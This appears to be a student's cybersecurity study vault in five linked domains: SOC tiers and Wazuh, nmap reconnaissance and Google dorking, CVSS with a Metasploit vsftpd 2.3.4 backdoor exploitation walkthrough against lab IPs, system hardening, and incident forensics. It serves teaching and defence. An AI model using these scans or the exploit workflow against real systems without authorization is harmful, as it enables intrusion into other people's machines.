## Vault Domain Navigation
- [[Domain 1 - SOC Ops & Threat Intelligence]]
- [[Domain 2 - Reconnaissance & Active Scanning]]
- [[Domain 3 - Vulnerability Assessment & Security Reporting]]
- [[Domain 4 - System Hardening & Access Control]]
- [[Domain 5 - Cloud Security & Incident Forensics]]

---

# [[Domain 1 - SOC Ops & Threat Intelligence]]

#soc #threat-intel #siem #wazuh #cyber-kill-chain #mitre-attack #stride

## Related Domain Links
- [[Domain 2 - Reconnaissance & Active Scanning]] — Active scanning telemetry feeds directly into SOC alert correlation engines.
- [[Domain 3 - Vulnerability Assessment & Security Reporting]] — Threat intelligence guides CVSS risk prioritization.
- [[Domain 4 - System Hardening & Access Control]] — System hardening reduces alert volume for SOC Tier 1 analysts.
- [[Domain 5 - Cloud Security & Incident Forensics]] — SIEM alert triggers initiate the formal Incident Response lifecycle.

---

## 1. Security Operations Center (SOC) Architecture & Tier Structure
Modern Security Operations Centers rely on a structured, multi-tier operational framework to triage, escalate, and mitigate enterprise threats efficiently.

### Operational Escalation Hierarchy
- **Tier 1 (Triage & Validation)**: Responsible for continuous monitoring, initial alert ingestion, basic ticket validation, and executing standard automated playbooks.
- **Tier 2 (Incident Response & Containment)**: Handles escalated, active security incidents, deep log analysis, attack surface containment, and system eradication.
- **Tier 3 (Threat Hunting & Advanced Analytics)**: Focuses on proactive threat hunting, custom correlation rule development, long-term traffic analysis, and IOC/IOA integration.
- **Tier 4 / CISO (Executive Governance & Risk Management)**: Manages strategic security architecture, regulatory compliance, legal notifications, and organizational risk budgets.

---

## 2. SIEM Architecture & Wazuh XDR Deployment
Security Information and Event Management (SIEM) systems aggregate telemetry across distributed endpoints, network devices, and application logs to provide centralized threat visibility.

### Wazuh Core Components
1. **Wazuh Agent**: Lightweight endpoint daemon deployed on target hosts to collect system logs, monitor file integrity (FIM), and inspect running processes.
2. **Wazuh Server**: Central processing engine that parses incoming agent telemetry, evaluates events against detection rulesets, and generates security alerts.
3. **Wazuh Indexer**: Scalable search engine that stores, indexes, and optimizes query response times for historical alert datasets.
4. **Wazuh Dashboard**: Flexible web UI used by analysts to visualize security events, track compliance baselines, and map alerts to MITRE ATT&CK tactics.

```bash
# Automated Wazuh Server All-in-One Deployment Command
curl -sO https://packages.wazuh.com/4.14/wazuh-install.sh && sudo bash ./wazuh-install.sh -a
```

### SIEM Search Logic & Query Operators
SIEM correlation engines rely on boolean logic and aggregation pipelines to filter noise:
- `AND / OR`: Combines multiple search conditions (e.g., `user='admin' AND fail=1`).
- `NOT`: Excludes specific benign noise (e.g., `NOT src_ip='10.0.*'`).
- `* (Wildcard)`: Matches dynamic strings (e.g., `process='cmd.exe*'`).
- `Stats`: Aggregates alert metrics across dimensions (e.g., `| stats count by user`).

---

## 3. Threat Intelligence Frameworks & Threat Modeling
To move beyond reactive IP blocking, security teams utilize structured analytical frameworks to dissect adversary TTPs (Tactics, Techniques, and Procedures).

### Indicators of Compromise (IOCs) vs. Indicators of Attack (IOAs)
- **Indicators of Compromise (IOCs)**: *Reactive evidence* left behind post-exploitation (e.g., known bad file hashes, malicious C2 IP addresses, registry keys).
- **Indicators of Attack (IOAs)**: *Proactive behavioral telemetry* identifying an attack in progress (e.g., unauthorized code execution, lateral movement attempts, memory injection).

### Cyber Kill Chain (Lockheed Martin)
A linear 7-stage model detailing the attacker's path from initial reconnaissance to final goal:
$$\text{Reconnaissance} \longrightarrow \text{Weaponization} \longrightarrow \text{Delivery} \longrightarrow \text{Exploitation} \longrightarrow \text{Installation} \longrightarrow \text{Command \& Control (C2)} \longrightarrow \text{Actions on Objectives}$$

### MITRE ATT&CK & STRIDE Frameworks
- **MITRE ATT&CK**: Matrix mapping real-world adversary behavior into tactical goals and technical execution methods.
- **STRIDE Threat Model**: Proactive design-phase security model:
  - **S**poofing (Identity) $\rightarrow$ Authentication defense.
  - **T**ampering (Data) $\rightarrow$ Integrity controls.
  - **R**epudiation (Actions) $\rightarrow$ Non-repudiation logging.
  - **I**nformation Disclosure (Data Leak) $\rightarrow$ Encryption.
  - **D**enial of Service (Availability) $\rightarrow$ Rate limiting / Redundancy.
  - **E**levation of Privilege (Access) $\rightarrow$ Least privilege authorization.

---

# [[Domain 2 - Reconnaissance & Active Scanning]]

#recon #osint #nmap #banner-grabbing #kali-linux #pentesting

## Related Domain Links
- [[Domain 1 - SOC Ops & Threat Intelligence]] — Active scanning triggers SOC alert thresholds.
- [[Domain 3 - Vulnerability Assessment & Security Reporting]] — Open port profiles feed directly into Exploit-DB vulnerability mapping.
- [[Domain 4 - System Hardening & Access Control]] — Reconnaissance reveals exposed services that require hardening.

---

## 1. Legal Authorization & Assessment Scoping
Before initiating technical security testing, ethical hackers must establish strict legal safeguards:
- **Scope Definition**: Explicit written agreement detailing allowed target IP ranges, subdomains, and forbidden infrastructure.
- **Rules of Engagement (RoE)**: Administrative parameters governing operational windows, permitted testing techniques, and emergency contact procedures.
- **Authorization Letter**: Signed legal agreement proving authorization to avoid civil and criminal liability.

---

## 2. Passive OSINT & Web Intelligence Gathering
Passive reconnaissance collects intelligence without sending direct network packets to target infrastructure.

### Search Engine Dorking Operators
- `site:target.com`: Restricts query results to a specific domain.
- `filetype:pdf` / `filetype:env`: Filters for specific sensitive file extensions.
- `inurl:admin`: Searches for specific path strings within URLs.
- `intitle:"Index of"`: Identifies directory listing vulnerabilities.

### OSINT Tooling Suite
- **`theHarvester`**: Automated email, name, and subdomain harvester (`theharvester -d target.com -b google`).
- **`whatweb`**: Web technology stack fingerprinter (`whatweb http://192.168.56.102`).
- **`Wappalyzer`**: Browser plugin identifying underlying server frameworks and CMS versions.
- **`Wayback Machine`**: Archives historical site snapshots to recover exposed commented-out credentials or retired subdomains.

---

## 3. Active Nmap Scanning Syntax & Execution
Active scanning sends traffic directly to target ports to identify live hosts, active services, and operating systems.

```bash
# Host Discovery (Ping Sweep)
nmap -sn 192.168.56.0/24

# TCP SYN Stealth Scan (Requires Root)
sudo nmap -sS 192.168.56.102

# UDP Port Scan (Scans connectionless UDP services)
sudo nmap -sU -p 53,69,123,161 192.168.56.101

# Combined Version & OS Detection Scan
sudo nmap -sS -sV -O --osscan-guess 192.168.56.102

# Fast Scan with Performance Tuning
nmap -p- --min-rate 1000 --max-retries 1 -T4 192.168.56.101

# Script Scanning (NSE)
sudo nmap --script=http-enum 192.168.56.101
sudo nmap --script=vuln 192.168.56.101
```

### Timing Templates (`-T0` to `-T5`)
- `-T0 (Paranoid)` / `-T1 (Sneaky)`: IDS/IPS evasion using extremely slow packet intervals.
- `-T2 (Polite)` / `-T3 (Normal)`: Bandwidth-friendly default scanning.
- `-T4 (Aggressive)` / `-T5 (Insane)`: Fast local network scanning; higher risk of dropping packets.

---

## 4. Banner Grabbing & Service Fingerprinting
Service banners reveal software vendor names and exact build versions.

```bash
# Netcat Manual Banner Grab
nc -nv 192.168.56.102 80

# cURL Server Header Interrogation
curl -I http://192.168.56.102
curl -v http://192.168.56.102 2>&1 | head -30

# Automated Nmap Banner Grabbing
sudo nmap --script=banner 192.168.56.101 -p 21,22,25,80
```

---

# [[Domain 3 - Vulnerability Assessment & Security Reporting]]

#vulnerability-management #cvss #metasploit #exploit-db #reporting

## Related Domain Links
- [[Domain 2 - Reconnaissance & Active Scanning]] — Nmap service version output feeds directly into vulnerability identification.
- [[Domain 4 - System Hardening & Access Control]] — Disabling vulnerable daemons mitigates exploit findings.
- [[Domain 5 - Cloud Security & Incident Forensics]] — Active exploitation attempts trigger Incident Response forensic procedures.

---

## 1. CVSS v3.x Vulnerability Scoring Metrics
The Common Vulnerability Scoring System (CVSS) provides an open framework for communicating the characteristics and severity of software vulnerabilities.

### Exploitability Sub-Score Metrics
| Metric | Description | Values & Weights |
| :--- | :--- | :--- |
| **Attack Vector (AV)** | Context of exploit execution | Network (0.85) / Adjacent (0.62) / Local (0.55) / Physical (0.20) |
| **Attack Complexity (AC)** | Conditions beyond attacker control | Low (0.77) / High (0.44) |
| **Privileges Required (PR)** | Level of privileges needed | None (0.85) / Low (0.62) / High (0.27) |
| **User Interaction (UI)** | Human involvement required | None (0.85) / Required (0.62) |

$$\text{Core CVSS Rule: } \text{Lower AC} + \text{PR: None} + \text{UI: None} + \text{AV: Network} \Longrightarrow \text{Highest Exploitability Score}$$

---

## 2. Vulnerability Lookup & Metasploit Framework (`msfconsole`)
Once service versions are fingerprinted, security analysts query vulnerability databases and execute validation exploits.

### Local Exploit-DB Queries (`searchsploit`)
```bash
searchsploit vsftpd 2.3.4
searchsploit Apache 2.4.41
searchsploit Samba 3.X
```

### Metasploit Exploitation Workflow
```bash
# Launch Quiet MSF Console
sudo msfconsole -q

# Search & Select Module
msf6 > search vsftpd 2.3.4
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor

# Configure Options
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show options
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.102
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.101
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit

# Post-Exploitation Shell Verification
id
whoami
hostname
uname -a
```

---

## 3. Professional Security Reporting (PTES Standard)
A professional penetration test culminates in a structured report adhering to the Penetration Testing Execution Standard (PTES):
1. **Executive Summary**: Non-technical overview of tested scope, overall risk posture, and primary recommendation.
2. **Scope & Methodology**: List of target IPs, engagement timeframe, authorized testing tools, and rules of engagement.
3. **Findings Summary Table**: Matrix detailing Vulnerability Title, Affected Asset (IP:Port), CVSS Score, and Risk Rating.
4. **Detailed Findings**: Technical breakdowns containing CVE ID, Description, Proof of Concept (exact commands + screenshots), Impact, and Specific Remediation.
5. **Remediation Roadmap**: Prioritized action plan divided into Immediate, Short-Term, and Long-Term phases.
6. **Appendix**: Appended raw Nmap scan text files (`vuln_scan.txt`) and evidence screenshots.

---

# [[Domain 4 - System Hardening & Access Control]]

#system-hardening #firewall #access-control #dacl #mic #windows-security

## Related Domain Links
- [[Domain 2 - Reconnaissance & Active Scanning]] — Hardening closes exposed ports discovered during reconnaissance scans.
- [[Domain 3 - Vulnerability Assessment & Security Reporting]] — System hardening eliminates vulnerabilities highlighted in security reports.
- [[Domain 5 - Cloud Security & Incident Forensics]] — Least privilege access models contain lateral movement during security incidents.

---

## 1. Attack Surface Reduction & Process Auditing
System hardening reduces risk by removing unnecessary software daemons, auditing listening sockets, and locking administrative access.

```bash
# Audit Active Listening Sockets & Process PIDs
sudo ss -tulnp

# Audit Running System Services
sudo ps aux > services.txt

# Shut Down Unnecessary Legacy Samba Services
sudo systemctl stop smbd nmbd
sudo systemctl disable smbd nmbd

# Force Legacy SSH Connection (Allowing RSA key exchange override)
ssh -oHostKeyAlgorithms=+ssh-rsa msfadmin@192.168.56.101
```

### Host Firewall Default-Deny Architecture
Host firewalls enforce a strict default-deny policy, blocking all inbound traffic except explicitly authorized management services (e.g., SSH Port 22).

---

## 2. Windows Access Control Models (DACLs & MIC)
Windows security combines user-based discretionary permissions with mandatory integrity isolation.

### Discretionary Access Control Lists (DACL) Evaluation Order
When a process requests access to a target object, the Windows Security Reference Monitor (SRM) checks DACLs in strict sequence:
1. Builds the process's **Access Token** (User SID, Group SIDs, Privileges).
2. Evaluates explicit **Deny ACEs FIRST**. If a Deny ACE matches the requested permission, access is **denied immediately**.
3. Evaluates explicit **Allow ACEs** until access is fully granted or the list ends (**Implicit Deny**).
4. **Empty DACL**: Present but zero ACEs $\rightarrow$ Access Denied to all.
5. **NULL DACL**: Missing DACL $\rightarrow$ Full Access to all (Critical Misconfiguration).

### Mandatory Integrity Control (MIC) & "No Write Up" Rule
MIC adds integrity labels to processes and objects regardless of DACL settings:
- **Integrity Tiers**: Low $\longrightarrow$ Medium $\longrightarrow$ High $\longrightarrow$ System.
- **The "No Write Up" Rule**: Evaluated after DACL checks. Prevents a process at a lower integrity level (e.g., Low-integrity web browser) from writing to or modifying a higher-integrity object (e.g., Medium-integrity user document), maintaining sandbox isolation.

```cmd
:: Create Low-Integrity Process Command Shell
copy C:\Windows\System32\cmd.exe C:\MAC_Lab\lowcmd.exe
icacls C:\MAC_Lab\lowcmd.exe /setintegritylevel Low
```

---

# [[Domain 5 - Cloud Security & Incident Forensics]]

#cloud-security #incident-response #digital-forensics #tcpdump #wireshark #pcap

## Related Domain Links
- [[Domain 1 - SOC Ops & Threat Intelligence]] — SOC alert triggers initiate formal incident escalation and digital forensics.
- [[Domain 4 - System Hardening & Access Control]] — Forensic root-cause analysis informs post-incident system hardening baselines.

---

## 1. Cloud Security Architecture & Governance
Cloud security shifts focus away from traditional physical network perimeters toward identity and access management.

### Shared Responsibility Model
- **Infrastructure as a Service (IaaS)**: Cloud provider manages physical hardware and hypervisors; customer manages OS, runtime, applications, firewalls, and data.
- **Platform as a Service (PaaS)**: Cloud provider manages hardware, OS, and database engines; customer manages application code and data.
- **Software as a Service (SaaS)**: Cloud provider manages entire infrastructure and software stack; customer manages user access, identities, and data.

### Identity as the Perimeter & CASBs
- **Identity & Access Management (IAM)**: Core security boundary leveraging Multi-Factor Authentication (MFA) and Least Privilege roles.
- **Cloud Access Security Broker (CASB)**: Security enforcement point between enterprise users and cloud service providers to enforce security policies and block exposed storage buckets.

---

## 2. NIST Incident Response Lifecycle
When a security incident occurs, defenders follow a structured 6-phase response lifecycle:
$$\text{Preparation} \longrightarrow \text{Detection \& Analysis} \longrightarrow \text{Containment} \longrightarrow \text{Eradication} \longrightarrow \text{Recovery} \longrightarrow \text{Post-Incident Review}$$

### Immediate First-Response Actions
1. **Network Isolation**: Immediately disconnect affected hosts (unplug Ethernet / disable Wi-Fi) without powering down systems to stop malware propagation while preserving volatile RAM memory.
2. **Traffic Blocking**: Update firewall ACLs to block external C2 IP addresses.
3. **Escalate & Declare**: Notify Incident Response Team (IRT) leadership to initiate legal and operational logs.

---

## 3. Digital Forensics Principles & Evidence Handling
Forensic investigations require strict evidence preservation to remain legally admissible in court.

### Order of Volatility (Collect Most Fragile Data First)
$$\text{RAM / Volatile Memory} \longrightarrow \text{Network State / Sockets} \longrightarrow \text{Running Processes} \longrightarrow \text{System Logs} \longrightarrow \text{Disk Image}$$

### Evidence Integrity & Cryptographic Hashing
Before analyzing evidence, investigators take a forensic bit-stream image of the source media and calculate a **SHA-256 cryptographic hash**. The hash of the copy must match the original exactly to prove chain of custody and data integrity.

---

## 4. Network Traffic Analysis (`tcpdump` & Wireshark)
Network telemetry provides packet-level visibility into security events.

```bash
# Read PCAP Capture File Disabling IP/Port Name Resolution
tcpdump -nn -r forensics-lab.pcap
```

### Forensic Traffic Analysis Capabilities & Limits
- **Capabilities**: Captures source/destination IPs, sequence numbers, connection durations, and unencrypted protocol headers.
- **Limitations**:
  1. **Encrypted Traffic**: HTTPS/TLS encryption hides application payload data.
  2. **Actor Attribution**: Network telemetry proves IP communications but cannot identify the specific human individual behind the keyboard without endpoint logs.
